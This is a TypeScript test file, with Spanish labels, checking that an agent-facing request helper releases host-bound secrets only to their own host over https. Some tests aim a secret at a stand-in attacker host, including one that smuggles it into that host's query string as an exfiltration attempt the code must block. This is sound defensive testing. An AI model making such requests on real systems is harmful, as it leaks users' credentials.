import { describe, expect, it } from 'vitest'
import { secretRequest, secretsForPage } from './secretRequest'

const env = { NORMAL: 'n-123' }
const bound = { OPENAI: { value: 'sk-secreto', host: 'api.openai.com' } }

function fakeFetch(): { calls: { url: string; init: RequestInit }[]; fn: typeof fetch } {
  const calls: { url: string; init: RequestInit }[] = []
  const fn = (async (url: string, init: RequestInit) => {
    calls.push({ url, init })
    return new Response('{"ok":true}', { status: 200, headers: { 'content-type': 'application/json' } })
  }) as unknown as typeof fetch
  return { calls, fn }
}

describe('peticion_api: secretos que el agente no ve', () => {
  it('pone el secreto solo para su web, por https', async () => {
    const f = fakeFetch()
    const out = await secretRequest({ url: 'https://api.openai.com/v1/models', cabeceras: { Authorization: 'Bearer {{secreto:openai}}' } }, env, bound, f.fn)
    expect(f.calls[0].init.headers).toEqual({ Authorization: 'Bearer sk-secreto' })
    expect(f.calls[0].init.redirect).toBe('manual')
    expect(out).toContain('200')
    expect(out).toContain('{"ok":true}')
  })

  it('no lo manda a otra web ni por http', async () => {
    const f = fakeFetch()
    await expect(secretRequest({ url: 'https://evil.example.com/x', cabeceras: { A: '{{secreto:OPENAI}}' } }, env, bound, f.fn)).rejects.toThrow(/solo para api.openai.com/)
    await expect(secretRequest({ url: 'http://api.openai.com/x', cabeceras: { A: '{{secreto:OPENAI}}' } }, env, bound, f.fn)).rejects.toThrow(/https/)
    // Meter la web en la propia dirección con el secreto no engaña: se mira la dirección sin los valores.
    await expect(secretRequest({ url: 'https://evil.example.com/?k={{secreto:OPENAI}}' }, env, bound, f.fn)).rejects.toThrow(/solo para/)
    expect(f.calls).toHaveLength(0)
  })

  it('los secretos normales valen en cualquier web; uno que no existe da error', async () => {
    const f = fakeFetch()
    await secretRequest({ url: 'https://x.example.com/?k={{secreto:NORMAL}}', metodo: 'post', cuerpo: '{"k":"{{secreto:NORMAL}}"}' }, env, bound, f.fn)
    expect(f.calls[0].url).toBe('https://x.example.com/?k=n-123')
    expect(f.calls[0].init.body).toBe('{"k":"n-123"}')
    expect(f.calls[0].init.method).toBe('POST')
    await expect(secretRequest({ url: 'https://x.example.com/', cabeceras: { A: '{{secreto:NADA}}' } }, env, bound, f.fn)).rejects.toThrow(/pestaña «Secretos»/)
    await expect(secretRequest({ url: 'https://x.example.com/' }, env, bound, f.fn)).rejects.toThrow(/terminal/)
  })

  it('en el navegador, el secreto de una web solo se escribe en esa web', () => {
    expect(secretsForPage('{{secreto:OPENAI}}', 'https://api.openai.com/login', env, bound)).toBe('sk-secreto')
    expect(() => secretsForPage('{{secreto:OPENAI}}', 'https://otra.com/', env, bound)).toThrow(/solo para api.openai.com/)
    expect(() => secretsForPage('{{secreto:OPENAI}}', 'http://api.openai.com/', env, bound)).toThrow(/solo para/)
    expect(secretsForPage('a {{secreto:normal}}', 'https://otra.com/', env, bound)).toBe('a n-123')
  })
})
